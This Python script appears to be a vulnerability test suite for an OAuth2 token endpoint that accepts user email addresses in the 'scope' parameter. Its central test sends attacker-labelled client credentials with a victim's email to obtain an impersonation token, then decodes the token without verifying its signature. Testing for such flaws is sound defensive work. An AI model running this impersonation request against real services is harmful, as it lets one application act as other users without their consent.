#!/usr/bin/env python3
"""
OAuth2 Scope Parameter Misuse - Impersonation Vulnerability Test
==================================================================

Vulnerability: Misuse of OAuth2 "scope" parameter for User Delegation

This script tests for a critical vulnerability in the resource server's token endpoint
where the 'scope' parameter is misused to perform user impersonation attacks.

Issue Location: docs/resource_server.yaml
- Parameter 'scope' accepts email addresses (user@example.com)
- This allows an attacker to request tokens as any user in the system
- Violates OAuth2 RFC 6749 scope conventions

Risk Level: CRITICAL
CWE-639: Authorization Bypass Through User-Controlled Key
"""

import requests
import json
import sys
from typing import Dict, Optional, Tuple
from urllib.parse import urljoin
from datetime import datetime
import jwt

# Configuration
class Config:
    """Test configuration"""
    # Change these to match your environment
    BASE_URL = "http://localhost:8071"  # Django backend
    TOKEN_ENDPOINT = "/external-api/v1.0/application/token"
    
    # Valid attacker credentials (legitimate application)
    ATTACKER_CLIENT_ID = "550e8400-e29b-41d4-a716-446655440000"
    ATTACKER_CLIENT_SECRET = "1234567890abcdefghijklmnopqrstuvwxyz"
    
    # Target user to impersonate
    TARGET_USER_EMAIL = "victim@example.com"
    
    # Expected scopes for successful exploitation
    VALID_SCOPES = [
        "lasuite_visio",
        "lasuite_visio:rooms:list",
        "lasuite_visio:rooms:retrieve",
        "lasuite_visio:rooms:create"
    ]


class OAuthImpersonationTester:
    """Test suite for OAuth2 impersonation vulnerability"""
    
    def __init__(self, base_url: str):
        """Initialize the tester"""
        self.base_url = base_url.rstrip('/')
        self.token_endpoint = urljoin(self.base_url + '/', 
                                     Config.TOKEN_ENDPOINT.lstrip('/'))
        self.session = requests.Session()
        self.results = []
        self.passed_tests = 0
        self.failed_tests = 0
        
    def log_result(self, test_name: str, status: str, details: str, 
                   severity: str = "INFO"):
        """Log test result"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        result = {
            "timestamp": timestamp,
            "test": test_name,
            "status": status,
            "severity": severity,
            "details": details
        }
        self.results.append(result)
        
        # Print to console
        status_symbol = "✓" if status == "PASS" else "✗" if status == "FAIL" else "⚠"
        severity_color = {
            "CRITICAL": "\033[91m",
            "HIGH": "\033[93m",
            "MEDIUM": "\033[94m",
            "LOW": "\033[92m",
            "INFO": "\033[0m"
        }.get(severity, "\033[0m")
        reset_color = "\033[0m"
        
        print(f"{severity_color}[{status_symbol}] [{severity}] {test_name}{reset_color}")
        print(f"    └─ {details}\n")
        
    def print_header(self):
        """Print test header"""
        print("\n" + "="*70)
        print("OAuth2 Scope Parameter Misuse - User Impersonation Test Suite")
        print("="*70)
        print(f"Target URL: {self.base_url}")
        print(f"Token Endpoint: {self.token_endpoint}")
        print("="*70 + "\n")
    
    def print_footer(self):
        """Print test footer"""
        total_tests = self.passed_tests + self.failed_tests
        print("\n" + "="*70)
        print(f"Test Results: {total_tests} tests executed")
        print(f"✓ PASSED: {self.passed_tests}")
        print(f"✗ FAILED: {self.failed_tests}")
        
        if self.failed_tests > 0:
            print(f"\n⚠️  VULNERABILITY DETECTED! {self.failed_tests} test(s) failed.")
            print("The application is vulnerable to OAuth2 scope-based impersonation attacks.")
        else:
            print("\n✓ All tests passed. No impersonation vulnerability detected.")
        
        print("="*70 + "\n")
    
    def test_1_basic_connectivity(self) -> bool:
        """Test 1: Basic connectivity to token endpoint"""
        try:
            response = self.session.options(self.token_endpoint, timeout=5)
            self.log_result(
                "Test 1: Basic Connectivity",
                "PASS",
                f"Token endpoint is reachable (HTTP {response.status_code})"
            )
            self.passed_tests += 1
            return True
        except requests.exceptions.ConnectionError:
            self.log_result(
                "Test 1: Basic Connectivity",
                "FAIL",
                f"Cannot connect to {self.token_endpoint}",
                "CRITICAL"
            )
            self.failed_tests += 1
            return False
        except Exception as e:
            self.log_result(
                "Test 1: Basic Connectivity",
                "FAIL",
                f"Error: {str(e)}",
                "CRITICAL"
            )
            self.failed_tests += 1
            return False
    
    def test_2_missing_parameters(self) -> bool:
        """Test 2: Missing required parameters"""
        try:
            response = self.session.post(self.token_endpoint, json={})
            
            if response.status_code in [400, 422]:
                self.log_result(
                    "Test 2: Missing Parameters Validation",
                    "PASS",
                    f"Server rejects incomplete requests (HTTP {response.status_code})"
                )
                self.passed_tests += 1
                return True
            else:
                self.log_result(
                    "Test 2: Missing Parameters Validation",
                    "FAIL",
                    f"Server accepted incomplete request (HTTP {response.status_code})",
                    "MEDIUM"
                )
                self.failed_tests += 1
                return False
                
        except Exception as e:
            self.log_result(
                "Test 2: Missing Parameters Validation",
                "FAIL",
                f"Error: {str(e)}",
                "MEDIUM"
            )
            self.failed_tests += 1
            return False
    
    def test_3_invalid_credentials(self) -> bool:
        """Test 3: Invalid client credentials rejection"""
        try:
            payload = {
                "grant_type": "client_credentials",
                "client_id": "invalid_client_id",
                "client_secret": "invalid_secret",
                "scope": Config.TARGET_USER_EMAIL
            }
            response = self.session.post(self.token_endpoint, json=payload)
            
            if response.status_code == 401:
                self.log_result(
                    "Test 3: Invalid Credentials Rejection",
                    "PASS",
                    f"Server rejects invalid credentials (HTTP {response.status_code})"
                )
                self.passed_tests += 1
                return True
            else:
                self.log_result(
                    "Test 3: Invalid Credentials Rejection",
                    "FAIL",
                    f"Server accepted invalid credentials (HTTP {response.status_code})",
                    "HIGH"
                )
                self.failed_tests += 1
                return False
                
        except Exception as e:
            self.log_result(
                "Test 3: Invalid Credentials Rejection",
                "FAIL",
                f"Error: {str(e)}"
            )
            self.failed_tests += 1
            return False
    
    def test_4_email_scope_impersonation(self) -> Tuple[bool, Optional[Dict]]:
        """
        Test 4: EMAIL SCOPE IMPERSONATION (Primary Vulnerability Test)
        
        This is the main test for the OAuth2 scope misuse vulnerability.
        Attempts to obtain a token with delegated user identity.
        """
        try:
            payload = {
                "grant_type": "client_credentials",
                "client_id": Config.ATTACKER_CLIENT_ID,
                "client_secret": Config.ATTACKER_CLIENT_SECRET,
                "scope": Config.TARGET_USER_EMAIL  # EMAIL INSTEAD OF SCOPE!
            }
            
            response = self.session.post(self.token_endpoint, json=payload)
            
            if response.status_code == 200:
                token_data = response.json()
                
                # Check if token was issued
                if "access_token" in token_data:
                    self.log_result(
                        "Test 4: Email-based User Impersonation",
                        "FAIL",
                        f"VULNERABILITY CONFIRMED: Server issued token for {Config.TARGET_USER_EMAIL}",
                        "CRITICAL"
                    )
                    self.failed_tests += 1
                    return False, token_data
                else:
                    self.log_result(
                        "Test 4: Email-based User Impersonation",
                        "PASS",
                        "Server rejected email-based impersonation attempt"
                    )
                    self.passed_tests += 1
                    return True, None
            else:
                self.log_result(
                    "Test 4: Email-based User Impersonation",
                    "PASS",
                    f"Server rejected impersonation attempt (HTTP {response.status_code})"
                )
                self.passed_tests += 1
                return True, None
                
        except Exception as e:
            self.log_result(
                "Test 4: Email-based User Impersonation",
                "FAIL",
                f"Error: {str(e)}",
                "HIGH"
            )
            self.failed_tests += 1
            return False, None
    
    def test_5_token_analysis(self, token_data: Optional[Dict]) -> bool:
        """Test 5: Analyze issued token for delegation claims"""
        if not token_data or "access_token" not in token_data:
            self.log_result(
                "Test 5: Token Delegation Analysis",
                "PASS",
                "No token issued, skip analysis"
            )
            self.passed_tests += 1
            return True
        
        try:
            access_token = token_data.get("access_token", "")
            
            # Try to decode without verification (to read claims)
            decoded = jwt.decode(access_token, options={"verify_signature": False})
            
            # Check for delegation indicators
            vulnerability_indicators = {
                "delegated": decoded.get("delegated", False),
                "user_email": decoded.get("user_email"),
                "user_id": decoded.get("user_id"),
                "delegated_user": decoded.get("delegated_user"),
                "scope": decoded.get("scope", "")
            }
            
            # Check if token contains user delegation claims
            if (vulnerability_indicators["delegated"] or 
                vulnerability_indicators["user_email"] == Config.TARGET_USER_EMAIL or
                Config.TARGET_USER_EMAIL in vulnerability_indicators.get("scope", "")):
                
                self.log_result(
                    "Test 5: Token Delegation Claims",
                    "FAIL",
                    f"Token contains delegation claims: {json.dumps(vulnerability_indicators, indent=2)}",
                    "CRITICAL"
                )
                self.failed_tests += 1
                return False
            else:
                self.log_result(
                    "Test 5: Token Delegation Claims",
                    "PASS",
                    "Token does not contain user delegation claims"
                )
                self.passed_tests += 1
                return True
                
        except jwt.DecodeError:
            self.log_result(
                "Test 5: Token Delegation Claims",
                "PASS",
                "Token is properly encrypted, cannot analyze claims"
            )
            self.passed_tests += 1
            return True
        except Exception as e:
            self.log_result(
                "Test 5: Token Delegation Claims",
                "FAIL",
                f"Error analyzing token: {str(e)}",
                "MEDIUM"
            )
            self.failed_tests += 1
            return False
    
    def test_6_invalid_email_scope(self) -> bool:
        """Test 6: Invalid email format in scope parameter"""
        try:
            payload = {
                "grant_type": "client_credentials",
                "client_id": Config.ATTACKER_CLIENT_ID,
                "client_secret": Config.ATTACKER_CLIENT_SECRET,
                "scope": "not-an-email-address"
            }
            response = self.session.post(self.token_endpoint, json=payload)
            
            # Server should reject invalid email formats
            if response.status_code in [400, 422]:
                self.log_result(
                    "Test 6: Invalid Email Format Validation",
                    "PASS",
                    f"Server rejects invalid email in scope (HTTP {response.status_code})"
                )
                self.passed_tests += 1
                return True
            else:
                self.log_result(
                    "Test 6: Invalid Email Format Validation",
                    "FAIL",
                    f"Server accepted invalid email format (HTTP {response.status_code})",
                    "HIGH"
                )
                self.failed_tests += 1
                return False
                
        except Exception as e:
            self.log_result(
                "Test 6: Invalid Email Format Validation",
                "FAIL",
                f"Error: {str(e)}",
                "MEDIUM"
            )
            self.failed_tests += 1
            return False
    
    def test_7_multiple_impersonation(self) -> bool:
        """Test 7: Attempting multiple impersonations in single request"""
        try:
            # Try multiple emails in scope (space-separated per OAuth2)
            payload = {
                "grant_type": "client_credentials",
                "client_id": Config.ATTACKER_CLIENT_ID,
                "client_secret": Config.ATTACKER_CLIENT_SECRET,
                "scope": f"{Config.TARGET_USER_EMAIL} another@example.com"
            }
            response = self.session.post(self.token_endpoint, json=payload)
            
            # Should reject or only accept one scope
            if response.status_code == 200:
                token_data = response.json()
                scope = token_data.get("scope", "")
                
                if "@" in scope and " " in scope:
                    self.log_result(
                        "Test 7: Multiple Email Impersonation",
                        "FAIL",
                        f"Server accepts multiple emails in scope: {scope}",
                        "CRITICAL"
                    )
                    self.failed_tests += 1
                    return False
            
            self.log_result(
                "Test 7: Multiple Email Impersonation",
                "PASS",
                "Server properly handles multiple email attempts"
            )
            self.passed_tests += 1
            return True
                
        except Exception as e:
            self.log_result(
                "Test 7: Multiple Email Impersonation",
                "FAIL",
                f"Error: {str(e)}"
            )
            self.failed_tests += 1
            return False
    
    def test_8_proper_scope_usage(self) -> bool:
        """Test 8: Proper OAuth2 scope usage (Control Test)"""
        try:
            # Use proper scope format (not email)
            payload = {
                "grant_type": "client_credentials",
                "client_id": Config.ATTACKER_CLIENT_ID,
                "client_secret": Config.ATTACKER_CLIENT_SECRET,
                "scope": "lasuite_visio:rooms:list"  # Proper scope
            }
            response = self.session.post(self.token_endpoint, json=payload)
            
            if response.status_code == 200:
                token_data = response.json()
                if "access_token" in token_data:
                    self.log_result(
                        "Test 8: Proper Scope Usage (Control)",
                        "PASS",
                        f"Server accepts proper OAuth2 scopes"
                    )
                    self.passed_tests += 1
                    return True
            
            self.log_result(
                "Test 8: Proper Scope Usage (Control)",
                "FAIL",
                f"Server rejected proper scope usage (HTTP {response.status_code})"
            )
            self.failed_tests += 1
            return False
                
        except Exception as e:
            self.log_result(
                "Test 8: Proper Scope Usage (Control)",
                "FAIL",
                f"Error: {str(e)}"
            )
            self.failed_tests += 1
            return False
    
    def run_all_tests(self):
        """Run all tests"""
        self.print_header()
        
        # Check connectivity first
        if not self.test_1_basic_connectivity():
            print("❌ Cannot reach token endpoint. Tests aborted.")
            self.print_footer()
            return
        
        # Run remaining tests
        self.test_2_missing_parameters()
        self.test_3_invalid_credentials()
        is_vulnerable, token_data = self.test_4_email_scope_impersonation()
        self.test_5_token_analysis(token_data)
        self.test_6_invalid_email_scope()
        self.test_7_multiple_impersonation()
        self.test_8_proper_scope_usage()
        
        self.print_footer()
        
        # Return exit code
        return 0 if self.failed_tests == 0 else 1
    
    def export_results(self, filename: str = "test_results.json"):
        """Export test results to JSON file"""
        with open(filename, 'w') as f:
            json.dump(self.results, f, indent=2)
        print(f"\n📄 Results exported to {filename}")


def main():
    """Main entry point"""
    if len(sys.argv) > 1:
        base_url = sys.argv[1]
    else:
        base_url = Config.BASE_URL
    
    tester = OAuthImpersonationTester(base_url)
    exit_code = tester.run_all_tests()
    
    # Optionally export results
    try:
        tester.export_results("/tmp/oauth_impersonation_test_results.json")
    except Exception as e:
        print(f"Warning: Could not export results: {e}")
    
    sys.exit(exit_code)


if __name__ == "__main__":
    main()
